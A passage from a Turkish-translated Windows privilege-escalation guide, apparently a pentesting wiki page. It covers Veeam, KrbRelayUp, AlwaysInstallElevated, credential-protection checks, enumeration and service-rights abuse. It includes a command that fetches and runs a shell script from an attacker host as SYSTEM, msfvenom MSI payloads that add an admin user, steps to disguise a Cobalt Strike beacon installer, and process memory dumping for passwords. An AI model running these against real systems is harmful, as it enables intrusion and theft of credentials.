- **Düzeltilmiş sürüm eşikleri**: Veeam, ilk düzeltilmiş sürümler olarak **11a build 11.0.1.1261 P20230227** ve **12 build 12.0.0.1420 P20230223** sürümlerini listeler; daha önceki sürümler etkilenir. Yalnızca dört parçalı bir dosya sürümü, yamalanmamış temel derlemeyi aynı derleme numaralarındaki daha sonraki bir yamadan ayırt edemez. Sınır derlemesini düzeltilmiş olarak nitelendirmeden önce yama tanımlayıcısını [satıcının derleme geçmişinden](https://www.veeam.com/kb2680) doğrulayın.
- **İstismar**: `VeeamHax.exe` gibi bir PoC'yi gerekli Veeam DLL'leriyle aynı dizine yerleştirin, ardından yerel soket üzerinden bir SYSTEM yükünü tetikleyin:

```powershell
.\VeeamHax.exe --cmd "powershell -ep bypass -c \"iex(iwr http://attacker/shell.ps1 -usebasicparsing)\""
```

Hizmet komutu SYSTEM olarak çalıştırır.

Atıfta bulunulan PoC, ek önkoşullar sağlandığında SYSTEM olarak komut çalıştırılabildiğini gösterir; satıcının duyurusu ise kimlik bilgilerini ifşa etme sorununu açıklar.

## KrbRelayUp

Varsayılan ortamla ilgili özgün açıklama şöyleydi:

Belirli koşullar altında Windows **etki alanı** ortamlarında bir **yerel ayrıcalık yükseltme** güvenlik açığı bulunur. Bu koşullar arasında **LDAP imzalamanın zorunlu kılınmadığı,** kullanıcıların **Kaynak Tabanlı Kısıtlı Yetkilendirme (RBCD)** yapılandırmalarına olanak veren kendi kendine izinlere sahip olduğu ve kullanıcıların etki alanında bilgisayar oluşturabildiği ortamlar yer alır. Bu **gereksinimlerin** **varsayılan ayarlar** kullanılarak karşılandığını belirtmek önemlidir.

Uygun bir COM sunucusu kimlik doğrulaması yaptığında ve aktarılan asıl kimliğin hedef nesne üzerinde hakları olduğunda, yerel bir Kerberos aktarımı düşük ayrıcalıklı oturum açma işleminden ayrıcalıklı bir dizin yazma işlemine geçebilir. [KrbRelay belgeleri](https://github.com/cube0x0/KrbRelay) hem RBCD hem de `msDS-KeyCredentialLink` (gölge kimlik bilgisi) LDAP yazma işlemlerini açıklar; KrbRelayUp bu yolların bazılarını otomatikleştirir. RBCD zinciri, geçerli yetkilendirme ve hedef nesne haklarını gerektirirken gölge kimlik bilgisi zinciri, anahtar kimlik bilgisi yazma haklarını ve sertifika kimlik doğrulama yolunu destekleyen bir KDC'yi gerektirir. Bu yollardan hiçbiri yalnızca etki alanı üyeliğinden kaynaklanmaz.

Gerçek DC'nin [LDAP imzalama](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-signing) ve [LDAPS kanal bağlama](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-channel-binding) ilkelerini, aktarılan kimliğin nesne ACL'sini ve seçilen COM sınıfının kimlik doğrulama ve kimliğe bürünme düzeylerini kontrol edin. Arayanın oturum açma türü ve kimlik bilgisi bağlamı önemlidir: WinRM oturumu, etkileşimli oturum açma veya yeni kimlik bilgileriyle oturum açmadan farklı davranabilir. Güvenlik duvarı/OXID yönlendirmesi ve yüklenen güncellemeler de sonucu değiştirebilir. İzin veren bir ilkeyi veya eşleşen bir ACL'yi incelenmesi gereken bir aday olarak değerlendirin; pasif numaralandırma COM zorlamasını, kimlik doğrulama aktarımını veya dizine yazmayı tetiklememelidir. Bir makine hesabının gölge kimlik bilgisi, makine biletiyle sonuçlanabilir ve yalnızca bu hesap gerekli dizin çoğaltma haklarına sahipse ayrı bir DCSync yoluna yol açabilir.

**istismarı şurada** bulun: [**https://github.com/Dec0ne/KrbRelayUp**](https://github.com/Dec0ne/KrbRelayUp)

Saldırı akışı hakkında daha fazla bilgi için [https://research.nccgroup.com/2019/08/20/kerberos-resource-based-constrained-delegation-when-an-image-change-leads-to-a-privilege-escalation/](https://research.nccgroup.com/2019/08/20/kerberos-resource-based-constrained-delegation-when-an-image-change-leads-to-a-privilege-escalation/)<sup>[[36]](#references)</sup> sayfasına göz atın

## AlwaysInstallElevated

**Bu** iki kayıt defteri girdisi **etkinse** (değer **0x1** ise), her türlü ayrıcalığa sahip kullanıcılar **yükleyebilir** NT AUTHORITY\\**SYSTEM** olarak `*.msi` dosyalarını (çalıştırabilir).

```bash
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

### <span class="translation-source-anchor" id="metasploit-payloads"></span>Metasploit yükleri

```bash
msfvenom -p windows/adduser USER=rottenadmin PASS=P@ssword123! -f msi-nouac -o alwe.msi #No uac format
msfvenom -p windows/adduser USER=rottenadmin PASS=P@ssword123! -f msi -o alwe.msi #Using the msiexec the uac won't be prompted
```

Bir Meterpreter oturumunuz varsa bu tekniği **`exploit/windows/local/always_install_elevated`** modülünü kullanarak otomatikleştirebilirsiniz.

### PowerUP

Ayrıcalıkları yükseltmek için geçerli dizinde bir Windows MSI ikili dosyası oluşturmak üzere PowerUp'taki `Write-UserAddMSI` komutunu kullanın. Bu betik, kullanıcı/grup ekleme istemi gösteren önceden derlenmiş bir MSI yükleyicisi oluşturur (bu nedenle GUI erişimine ihtiyacınız olacaktır):

```
Write-UserAddMSI
```

Ayrıcalıkları yükseltmek için oluşturulan ikili dosyayı çalıştırmanız yeterlidir.

### <span class="translation-source-anchor" id="msi-wrapper"></span>MSI Sarmalayıcısı

Bu aracı kullanarak bir MSI sarmalayıcısının nasıl oluşturulacağını öğrenmek için bu öğreticiyi okuyun. Yalnızca **komut satırlarını** **çalıştırmak** **istiyorsanız** bir "**.bat**" dosyasını da sarmalayabileceğinizi unutmayın.


{{#ref}}
msi-wrapper.md
{{#endref}}

### <span class="translation-source-anchor" id="create-msi-with-wix"></span>WIX ile MSI oluşturma


{{#ref}}
create-msi-with-wix.md
{{#endref}}

### <span class="translation-source-anchor" id="create-msi-with-visual-studio"></span>Visual Studio ile MSI oluşturma

- Cobalt Strike veya Metasploit ile `C:\privesc\beacon.exe` konumunda **yeni bir Windows EXE TCP yükü** **oluşturun** .
- **Visual Studio**'yu açın, **Yeni bir proje oluştur** 'u seçin ve arama kutusuna "installer" yazın. **Setup Wizard** projesini seçip **İleri**'ye tıklayın.
- Projeye **AlwaysPrivesc** gibi bir ad verin, konum olarak **`C:\privesc`** kullanın, **çözümü ve projeyi aynı dizine yerleştir** seçeneğini işaretleyin ve **Oluştur**'a tıklayın.
- Dahil edilecek dosyaları seçtiğiniz 4 adımdan 3.'süne ulaşana kadar **İleri** 'ye tıklamaya devam edin. **Ekle** 'ye tıklayıp az önce oluşturduğunuz Beacon yükünü seçin. Ardından **Son**'a tıklayın.
- **Çözüm Gezgini** 'nde **AlwaysPrivesc** projesini seçin ve **Özellikler** bölümünde **TargetPlatform** değerini **x86** 'dan **x64**'e değiştirin.
  - Yüklü uygulamanın daha meşru görünmesini sağlayabilecek **Yazar** ve **Üretici** gibi başka özellikleri de değiştirebilirsiniz.
- Projeye sağ tıklayın ve **Görünüm > Özel Eylemler**'i seçin.
- **Yükle** 'ye sağ tıklayın ve **Özel Eylem Ekle**'yi seçin.
- **Uygulama Klasörü**'ne çift tıklayın, **beacon.exe** dosyanızı seçin ve **Tamam**'a tıklayın. Böylece yükleyici çalıştırılır çalıştırılmaz beacon yükü yürütülür.
- **Özel Eylem Özellikleri** altında **Run64Bit** değerini **True** olarak değiştirin.
- Son olarak, **derleyin**.
  - Uyarı `File 'beacon-tcp.exe' targeting 'x64' is not compatible with the project's target platform 'x86'` gösterilirse platformu x64 olarak ayarladığınızdan emin olun.

### <span class="translation-source-anchor" id="msi-installation"></span>MSI Kurulumu

Kötü amaçlı `.msi` dosyasının **kurulumunu** gerçekleştirmek için **arka planda:**

```
msiexec /quiet /qn /i C:\Users\Steve.INFERNO\Downloads\alwe.msi
```

Bu güvenlik açığından yararlanmak için şunu kullanabilirsiniz: _exploit/windows/local/always_install_elevated_

## <span class="translation-source-anchor" id="antivirus-and-detectors"></span>Antivirüs ve Algılayıcılar

### <span class="translation-source-anchor" id="audit-settings"></span>Denetim Ayarları

Bu ayarlar nelerin **günlüğe kaydedileceğini** belirler; bu nedenle bunlara dikkat etmelisiniz.

```
reg query HKLM\Software\Microsoft\Windows\CurrentVersion\Policies\System\Audit
```

### WEF

Windows Olay İletimi, günlüklerin nereye gönderildiğini bilmek açısından önemlidir.

```bash
reg query HKLM\Software\Policies\Microsoft\Windows\EventLog\EventForwarding\SubscriptionManager
```

### LAPS

**LAPS** , bir etki alanına katılmış bilgisayarlardaki **yerel Yönetici parolalarını yönetmek** için tasarlanmıştır ve her parolanın **benzersiz, rastgele oluşturulmuş ve düzenli olarak güncellenmiş** olmasını sağlar. Bu parolalar Active Directory içinde güvenli bir şekilde saklanır ve yalnızca ACL'ler aracılığıyla yeterli izin verilmiş kullanıcılar tarafından erişilebilir. Bu kullanıcılar, yetkili olmaları hâlinde yerel yönetici parolalarını görüntüleyebilir.


{{#ref}}
../active-directory-methodology/laps.md
{{#endref}}

### WDigest

Etkinse, **düz metin parolalar LSASS'te saklanır** (Yerel Güvenlik Yetkilisi Alt Sistem Hizmeti).\
[**Bu sayfada WDigest hakkında daha fazla bilgi**](../stealing-credentials/credentials-protections.md#wdigest).

```bash
reg query 'HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest' /v UseLogonCredential
```

### <span class="translation-source-anchor" id="lsa-protection"></span>LSA Koruması

Microsoft, **Windows 8.1** ile birlikte, güvenilmeyen işlemlerin **belleğini okuma** veya kod yerleştirme girişimlerini **engellemek** ve sistemi daha iyi korumak için Yerel Güvenlik Yetkilisi'ne (LSA) yönelik gelişmiş koruma özelliğini kullanıma sundu.\
[**LSA Koruması hakkında daha fazla bilgi burada**](../stealing-credentials/credentials-protections.md#lsa-protection).

```bash
reg query 'HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\LSA' /v RunAsPPL
```

### <span class="translation-source-anchor" id="credentials-guard"></span>Kimlik Bilgileri Koruması

**Credential Guard** , **Windows 10** ile tanıtıldı. Amacı, bir cihazda depolanan kimlik bilgilerini pass-the-hash saldırıları gibi tehditlere karşı korumaktır. [**Credential Guard hakkında daha fazla bilgiye buradan ulaşabilirsiniz.**](../stealing-credentials/credentials-protections.md#credential-guard)

```bash
reg query 'HKLM\System\CurrentControlSet\Control\LSA' /v LsaCfgFlags
```

### <span class="translation-source-anchor" id="cached-credentials"></span>Önbelleğe Alınmış Kimlik Bilgileri

**Etki alanı kimlik bilgileri** , **Yerel Güvenlik Yetkilisi** (LSA) tarafından doğrulanır ve işletim sistemi bileşenleri tarafından kullanılır. Bir kullanıcının oturum açma verileri kayıtlı bir güvenlik paketi tarafından doğrulandığında, genellikle kullanıcı için etki alanı kimlik bilgileri oluşturulur.\
[**Önbelleğe Alınmış Kimlik Bilgileri hakkında daha fazla bilgiye buradan ulaşabilirsiniz**](../stealing-credentials/credentials-protections.md#cached-credentials).

```bash
reg query "HKEY_LOCAL_MACHINE\SOFTWARE\MICROSOFT\WINDOWS NT\CURRENTVERSION\WINLOGON" /v CACHEDLOGONSCOUNT
```

## <span class="translation-source-anchor" id="users--groups"></span>Kullanıcılar ve Gruplar

### <span class="translation-source-anchor" id="enumerate-users--groups"></span>Kullanıcıları ve Grupları Listeleme

Üyesi olduğunuz gruplardan herhangi birinin ilgi çekici izinlere sahip olup olmadığını kontrol etmelisiniz.

```bash
# CMD
net users %username% #Me
net users #All local users
net localgroup #Groups
net localgroup Administrators #Who is inside Administrators group
whoami /all #Check the privileges

# PS
Get-WmiObject -Class Win32_UserAccount
Get-LocalUser | ft Name,Enabled,LastLogon
Get-ChildItem C:\Users -Force | select Name
Get-LocalGroupMember Administrators | ft Name, PrincipalSource
```

### <span class="translation-source-anchor" id="privileged-groups"></span>Ayrıcalıklı gruplar

**Herhangi bir ayrıcalıklı grubun üyesiyseniz ayrıcalıklarınızı yükseltebilirsiniz**. Ayrıcalıklı gruplar ve ayrıcalıkları yükseltmek için bunların nasıl kötüye kullanılabileceği hakkında bilgiye buradan ulaşabilirsiniz:


{{#ref}}
../active-directory-methodology/privileged-groups-and-token-privileges.md
{{#endref}}

### <span class="translation-source-anchor" id="token-manipulation"></span>Belirteç manipülasyonu

Bu sayfada **belirtecin** ne olduğu hakkında **daha fazla bilgi edinin** : [**Windows Belirteçleri**](../authentication-credentials-uac-and-efs/index.html#access-tokens).\
**İlgi çekici belirteçler hakkında bilgi edinmek** ve bunların nasıl kötüye kullanılabileceğini öğrenmek için şu sayfaya göz atın:


{{#ref}}
privilege-escalation-abusing-tokens.md
{{#endref}}

### <span class="translation-source-anchor" id="logged-users--sessions"></span>Oturum açmış kullanıcılar / Oturumlar

```bash
qwinsta
klist sessions
```

### <span class="translation-source-anchor" id="home-folders"></span>Ana klasörler

```bash
dir C:\Users
Get-ChildItem C:\Users
```

### <span class="translation-source-anchor" id="password-policy"></span>Parola İlkesi

```bash
net accounts
```

### <span class="translation-source-anchor" id="get-the-content-of-the-clipboard"></span>Pano içeriğini alma

```bash
powershell -command "Get-Clipboard"
```

## <span class="translation-source-anchor" id="running-processes"></span>Çalışan işlemler

### <span class="translation-source-anchor" id="file-and-folder-permissions"></span>Dosya ve Klasör İzinleri

Öncelikle işlemleri listelerken **işlemin komut satırında parola olup olmadığını kontrol edin**.\
[**DLL Hijacking saldırılarından**](dll-hijacking/index.html) yararlanmak için **çalışan bir ikili dosyanın üzerine yazıp yazamayacağınızı** veya ikili dosyanın klasöründe yazma izniniz olup olmadığını kontrol edin:

```bash
Tasklist /SVC #List processes running and services
tasklist /v /fi "username eq system" #Filter "system" processes

#With allowed Usernames
Get-WmiObject -Query "Select * from Win32_Process" | where {$_.Name -notlike "svchost*"} | Select Name, Handle, @{Label="Owner";Expression={$_.GetOwner().User}} | ft -AutoSize

#Without usernames
Get-Process | where {$_.ProcessName -notlike "svchost*"} | ft ProcessName, Id
```

Çalışıyor olabilecek [**electron/cef/chromium hata ayıklayıcılarını** ](../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md) mutlaka kontrol edin; bunları ayrıcalıklarınızı yükseltmek için kötüye kullanabilirsiniz.

Bir hata ayıklayıcı dinleyicisi kısa süreliğine etkin olabilir; bu nedenle pasif bir bağlantı noktası görüntüsünde görünmemesi, hiçbir zaman açığa çıkmadığını kanıtlamaz. Gözlemlenen tüm dinleyicileri PID'si, işlem sahibi ve düşük ayrıcalıklı kullanıcının bu dinleyiciye erişebilme olanağıyla ilişkilendirin; yalnızca uygulama adı veya hata ayıklama bayrağı, kullanıcılar arası kod yürütmenin mümkün olduğunu kanıtlamaz. Düzenli numaralandırmayı hata ayıklayıcı komutları göndermek yerine pasif tutun.

**İşlem ikililerinin izinlerini denetleme**

```bash
for /f "tokens=2 delims='='" %%x in ('wmic process list full^|find /i "executablepath"^|find /i /v "system32"^|find ":"') do (
	for /f eol^=^"^ delims^=^" %%z in ('echo %%x') do (
		icacls "%%z"
2>nul | findstr /i "(F) (M) (W) :\\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo.
	)
)
```

**İşlem ikililerinin klasör izinleri denetleniyor (**[**DLL Hijacking**](dll-hijacking/index.html))

```bash
for /f "tokens=2 delims='='" %%x in ('wmic process list full^|find /i "executablepath"^|find /i /v
"system32"^|find ":"') do for /f eol^=^"^ delims^=^" %%y in ('echo %%x') do (
	icacls "%%~dpy\" 2>nul | findstr /i "(F) (M) (W) :\\" | findstr /i ":\\ everyone authenticated users
todos %username%" && echo.
)
```

### <span class="translation-source-anchor" id="snort-dynamic-preprocessor-directories"></span>Snort dinamik ön işlemci dizinleri

Snort 2, `snort.exe -c <config>` ile seçilen yapılandırmada belirtilen bir `dynamicpreprocessor directory` paylaşılan kitaplıkları yükleyebilir. Snort'u farklı bir hesap altında çalıştıran zamanlanmış görev veya hizmet için, bu yapılandırmayı ve belirtilen modül dizininin ACL'sini inceleyin. Belirteciniz burada dosya oluşturabiliyorsa bu yol, görev veya hizmet modülleri bir sonraki yüklediğinde kod yürütme açısından incelenmeye adaydır. Çalıştırma hesabının etkin ayrıcalıklarını, etkin yapılandırmayı, modül uyumluluğunu ve tüm ret veya paylaşım kısıtlamalarını doğrulayın; bir dizinin yazılabilir olması tek başına ayrıcalık yükseltmesini kanıtlamaz. [Snort'un dinamik ön işlemci belgeleri](https://www.snort.org/documents/dpx-readme), çalışma zamanı modül yüklemesini açıklar.

### <span class="translation-source-anchor" id="privileged-web-service-with-a-writable-document-root"></span>Yazılabilir belge köküne sahip ayrıcalıklı web hizmeti

Windows Apache kurulumunda, hizmetin yürütülebilir dosya yolunu ve çalıştırma hesabını, etkin `httpd.conf` dosyasındaki `DocumentRoot` ile karşılaştırın. Standart bir XAMPP düzeni için `C:\xampp\apache\conf\httpd.conf` dosyasını ve yapılandırılmış belge kökünün (genellikle `C:\xampp\htdocs`) ACL'sini inceleyin. Apache `LocalSystem` olarak çalışırken daha düşük ayrıcalıklı bir kullanıcı bu kökte dosya oluşturabiliyorsa, sunucu tarafı kod yürütme ana bilgisayarın ayrıcalık sınırını aşabilir. Hizmetin çalıştığını, tam yolun sunulduğunu ve sunucu tarafı işleyicinin dosya türünü işlediğini doğrulayın; kökün yazılabilir olması tek başına yalnızca dosya oluşturulabildiğini kanıtlar. Yazma amaçlı bir deneme yapmadan ACL'leri inceleyin:

```powershell
Get-CimInstance Win32_Service -Filter "Name='Apache2.4'" | Select-Object Name, State, StartName, PathName
Select-String -Path 'C:\xampp\apache\conf\httpd.conf' -Pattern '^\s*DocumentRoot\s+'
icacls 'C:\xampp\htdocs'
```

Standart bir WAMP kurulumunda hizmet, sürüm numarası içeren bir `C:\wamp64\bin\apache\apache*\bin\httpd.exe` dosyasını (32 bitlik bir düzende `C:\wamp\...`) işaret edebilir; yapılandırma dosyası bunun yanındaki `conf\httpd.conf` konumunda, varsayılan kök ise `C:\wamp64\www` veya `C:\wamp\www` olabilir. Hizmetin tam görüntüsünü, çalıştırma kimliğini, etkin `DocumentRoot` değerini (`${INSTALL_DIR}` genişletmesi ve sanal ana makine geçersiz kılmaları dâhil) ve kök ACL'sini birlikte denetleyin. Yazılabilir bir WAMP dizini, Apache'nin `SYSTEM` olarak çalıştığını veya gönderilen dosyayı yürüttüğünü kanıtlamaz. [Apache, Windows hizmetinin yapılandırmasını nasıl seçtiğini açıklar](https://httpd.apache.org/docs/2.4/platform/windows.html#winnt-service).

### <span class="translation-source-anchor" id="writable-iis-root-and-application-pool-network-identity"></span>Yazılabilir IIS kökü ve uygulama havuzunun ağ kimliği

IIS için, yazılabilir bir fiziksel dizini `applicationHost.config` içindeki **etkin bir site/uygulamayla** eşleyin, ardından yapılandırılmış havuzu ve sunucu tarafı işleyiciyi belirleyin. Sunulan bir dizine yerleştirilen kod, yalnızca IIS bu dosya türünü işliyorsa ve yola erişilebiliyorsa havuz kimliğiyle çalışır. Yazılabilir bir dizini kod yürütme olarak değerlendirmeden önce geçerli kullanıcının etkin dosya oluşturma erişimini, site çalışma durumunu, işleyiciyi ve yol başına geçersiz kılmaları denetleyin.

ASP.NET dinamik derlemesi, incelenmesi gereken ayrı bir yol oluşturur: uygulamanın derleme dizininde oluşturulan dosyalar. Varsayılan olarak ilgili .NET Framework kurulumunun altındaki `Temporary ASP.NET Files` dizini kullanılır, ancak uygulamanın `<compilation tempDirectory>` ayarı bunu değiştirebilir. [Microsoft konumu ve uygulama başına alt dizinleri belgeler](https://learn.microsoft.com/en-us/previous-versions/aspnet/ms366723%28v%3Dvs.100%29) ve [uygulama havuzları birbirine güvenmediğinde derleme dizinlerinin yalıtılmasını önerir](https://learn.microsoft.com/en-us/iis/manage/creating-websites/provisioning-iis-7-sites-for-shared-hosting#configuring-aspnet-temporary-compilation-directories). Daha düşük ayrıcalıklı bir belirteç, **belirli** uygulamanın önbelleğindeki oluşturulmuş kaynak kodunu değiştirebiliyorsa, uygulamanın bunu daha ayrıcalıklı bir [işçi süreci kimliği](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities) altında yeniden derleyip derlemediğini belirleyin. Tek başına bir dosya veya dizin ACL'si kod yürütüldüğünü kanıtlamaz: önbelleği etkin uygulama, etkin belirteç ve ACL, derleme ayarları, süreç kimliği ve olası bir yeniden derlemenin zamanlamasıyla ilişkilendirin. Salt okunur üstveri incelemesi yapın; sayım sırasında derlemeyi tetiklemeyin veya önbellek dosyalarını değiştirmeyin.

`ApplicationPoolIdentity` veya `NetworkService` olarak yapılandırılmış bir IIS havuzu, yerel belirteci düşük ayrıcalıklı olabilse de etki alanı kaynaklarında genellikle **ana bilgisayar bilgisayar hesabı** olarak kimlik doğrular. `LocalSystem` yerel olarak zaten yüksek ayrıcalıklıdır ve ağda da bilgisayar hesabını kullanır; `LocalService` ise normalde anonim ağ kimlik bilgileri sunar. Bir `SpecificUser` havuzu bunun yerine yapılandırılmış hesabını kullanır. [Microsoft bu kimlik türlerini belgeliyor](https://learn.microsoft.com/en-us/iis/configuration/system.applicationhost/applicationpools/add/processmodel) ve [uygulama havuzunun ağ kimliğini](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities). Kimlik ayarının belirtilmemesi, IIS sürümleri arasında farklılık gösteren havuz varsayılanlarının devralınmasına neden olabilir; bu nedenle havuz adından tahmin yürütmek yerine etkin yapılandırmayı belirleyin. Kod yürütme, ağda bilgisayar hesabı kimliği kullanan bir havuza ulaşıyorsa, **söz konusu bilgisayarın** dizin haklarını değerlendirin. [DCSync](../active-directory-methodology/dcsync.md), etki alanı adlandırma bağlamında çoğaltma hakları gerektirir; bir makine hesabı bileti veya ana bilgisayar rolü tek başına bu hakların varlığını kanıtlamaz. Pasif sayımda dosya yüklemeden, ağ kimlik doğrulaması yapmadan veya bilet istemeden yapılandırmayı ve ACL'leri inceleyin.

Yardımcı bir süreç başlatan, okunabilir bir ASP.NET işleyicisi için istekten türetilen her değeri kimlik doğrulama, şifre çözme, doğrulama ve komut oluşturma aşamalarında izleyin. Kod çözülmüş bir belirteci `ProcessStartInfo("cmd", "/c ...")` içine ekleyen bir işleyici, kabuk meta karakterlerinin komutu değiştirmesine olanak tanıyabilir; [Microsoft, `cmd`'nin özel karakterlerini belgeliyor](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/cmd). Güvenilmeyen bir arayanın kodu çözülmüş değeri gerçekten etkileyebildiğini ve işleyiciye ulaşabildiğini doğrulayın; ardından etkin uygulama havuzu veya kimliğine bürünülmüş kimliği ve alt sürecin kimliğini belirleyin. Okunabilir bir kaynak kodu satırı, localhost dinleyicisi veya belirteç biçimindeki bir zayıflık tek başına ayrıcalıklı komut yürütüldüğünü kanıtlamaz. Pasif sayım sırasında sahte istekler göndermeden veya yardımcı programı çalıştırmadan kaynak kodunu ve havuz yapılandırmasını inceleyin.

Windows üzerinde çalışan bir PHP hizmetinde, istekle denetlenen ve [`include` veya `require`](https://www.php.net/manual/en/function.include.php) yönergesine geçirilen bir yol, daha düşük kullanıcının yazabildiği bir PHP dosyasını işçi sürecinin kimliği altında çalıştırabilir. İsteğin ilgili deyime ulaşabildiğini, çözümlenen yolun düşük kullanıcının değiştirebildiği ve işçi sürecinin okuyabildiği bir dosyayı gösterdiğini, geçerli PHP yol kısıtlamalarının eklemeye izin verdiğini ve işçi sürecinin gerçekten daha yüksek ayrıcalıklarla çalıştığını doğrulayın. Tek başına bir loopback dinleyicisi veya yazılabilir dosya bu zinciri kanıtlamaz; pasif sayım sırasında uç noktayı çağırmadan kaynak kodunu, hizmet kimliğini ve dosya ACL'lerini inceleyin.

### <span class="translation-source-anchor" id="memory-password-mining"></span>Bellekteki parolaları bulma

Sysinternals'ın **procdump** aracını kullanarak çalışan bir sürecin bellek dökümünü oluşturabilirsiniz. FTP gibi hizmetlerin **kimlik bilgileri bellekte açık metin olarak bulunur**; belleği döküp kimlik bilgilerini okumayı deneyin.

```bash
procdump.exe -accepteula -ma <proc_name_tasklist>
```

### <span class="translation-source-anchor" id="insecure-gui-apps"></span>Güvenli olmayan GUI uygulamaları

**SYSTEM olarak çalışan uygulamalar, bir kullanıcının CMD başlatmasına veya dizinlere göz atmasına olanak tanıyabilir.**

Örnek: "Windows Yardım ve Destek" (Windows + F1), "komut istemi" için arama yapın, "Komut İstemi'ni açmak için tıklayın" seçeneğine tıklayın

### <span class="translation-source-anchor" id="privileged-project-file-import"></span>Ayrıcalıklı proje dosyası içe aktarma

Daha düşük yetkili bir kullanıcının yazabildiği bir bırakma dizinindeki projeleri otomatik olarak açan bir uygulama, içe aktarıcı hesabı kapsamında bir girdi güven sınırını aşar. **Yazılabilir tam yolu**, onu açan işlemi veya görevi, etkin kimliğini ve ayrıştırıcı derlemesini inceleyin. [Tarihî bir Ghidra proje açma/geri yükleme sorunu](https://github.com/NationalSecurityAgency/ghidra/issues/71), proje meta verilerinde XML harici varlıklarının kullanılmasına izin veriyordu; Windows'ta bir ağ varlığı, [giden SMB ve NTLM ilkesi](https://learn.microsoft.com/en-us/windows-server/storage/file-server/smb-ntlm-blocking) izin veriyorsa içe aktaran hesabının kimlik bilgileriyle kimlik doğrulamaya neden olabilir. Bu, kimlik bilgilerinin açığa çıkabileceğine dair bir işarettir; doğrudan yönetici erişimi anlamına gelmez: yanıtın ayrı bir yetkili veya savunmasız yol üzerinden kullanılabilir olması gerekir ve güncel derlemeler gerçek yama durumlarına göre değerlendirilmelidir. Pasif inceleme sırasında özel hazırlanmış bir projeyi açmayın; içe aktarma iş akışını ve ACL'leri inceleyin.

## <span class="translation-source-anchor" id="services"></span>Hizmetler

Hizmet Denetim Yöneticisi (SCM) nesnesinin [`SC_MANAGER_CREATE_SERVICE` hakkı](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights), mevcut bir hizmet üzerindeki haklardan ayrıdır. Bu hak için salt okunur bir [`OpenSCManager` erişim isteğinin](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-openscmanagerw) başarılı olması, incelenmesi gereken bir bulgudur; yeni bir hizmetin çalıştırılabileceğinin kanıtı değildir. [`CreateService` bir tanıtıcı döndürür](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-createservicew); bu tanıtıcı, oluşturma sırasında istenen hizmet erişim haklarını taşır; hizmeti daha sonra yeniden açmak ayrı bir erişim denetimi gerçekleştirir ve özgün tanıtıcı kullanılabilir olsa bile başarısız olabilir. Etkin yerel veya uzak belirteci, tanıtıcıya verilen hakları, hizmet hesabını, başlatma ilkesini ve yürütülebilir dosya yolunu ayrı ayrı doğrulayın. Pasif inceleme sırasında hizmet oluşturmayın veya başlatmayın.

Uzak bir hizmet yükleme yolu için bu SCM haklarını, hedefte **aynı ağ oturum açma** işleminin yazabildiği bir paylaşımla, paylaşımın temelindeki NTFS ACL'siyle ve hizmet hesabının çalıştırabileceği yerel bir yürütülebilir dosya yoluyla ilişkilendirin. Olağan dışı derecede geniş SCM haklarıyla dosya yerleştirme yolu birlikte mevcutsa yönetici olmayan bir hesap bu sınırı aşabilir; yönetim paylaşımı zorunlu bir ön koşul değildir. Yalnızca paylaşıma yazma erişimi veya tek başına SCM hizmet oluşturma bulgusu, yeni hizmetin daha yüksek bir kimlikle başlatılabileceğini kanıtlamaz.

Mevcut bir hizmet, yardımcı dosya `ImagePath` içinde bulunmasa bile başlangıçta, kapanışta veya başka bir yaşam döngüsü olayında yardımcı bir yürütülebilir dosyayı çağırabilir. Yardımcı dosya adı, daha düşük yetkili bir kullanıcının yazabildiği bir dizine çözümleniyorsa ve hizmet daha yüksek bir kimlikle çalışıyorsa, eksik yardımcı dosya koşullu bir değiştirme adayıdır. **Gerçek hizmet kodunu veya belgelenmiş yardımcı çağrısını**, çözümlenen yürütülebilir dosya yolunu ve arama sırasını, dizin oluşturma haklarını, hizmet kimliğini ve kullanılabilir bir yaşam döngüsü tetikleyicisini doğrulayın. Yazılabilir bir hizmet dizini veya eksik bir dosya tek başına, hizmetin dosyayı yüklediğini kanıtlamaz; pasif inceleme hizmeti başlatmamalı veya durdurmamalıdır.

Mevcut bir hizmet için [`SERVICE_START`, `StartService`'e bağımsız değişkenler sağlanmasına izin verir](https://learn.microsoft.com/en-us/windows/win32/api/winsvc/nf-winsvc-startservicew); bu, [`SERVICE_CHANGE_CONFIG`](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights) hakkından ayrıdır. Başlatma erişimini yalnızca bir denetim hakkı olarak görmeden önce hizmetin kodunu veya belgelenmiş arayüzünü inceleyin. Çağıranın seçtiği bir bağımsız değişkeni günlük ya da dışa aktarma yolu olarak kullanıyorsa hizmet kimliğini, bağımsız değişkenden yazma işlemine giden akışı, yol kısıtlamalarını ve **oluşturulan dosyanın** izinlerini doğrulayın. Korunan bir dizine yazma işlemi, ancak bu dosyayı kabul eden ayrı bir ayrıcalıklı tüketici veya yükleyici varsa ayrıcalık yükseltmeye dönüşebilir; tek başına yazılabilir bir günlük ya da başlatma hakkı yeterli değildir. Pasif envanter çıkarma sırasında hizmet başlatılmamalı veya test dosyası oluşturulmamalıdır.

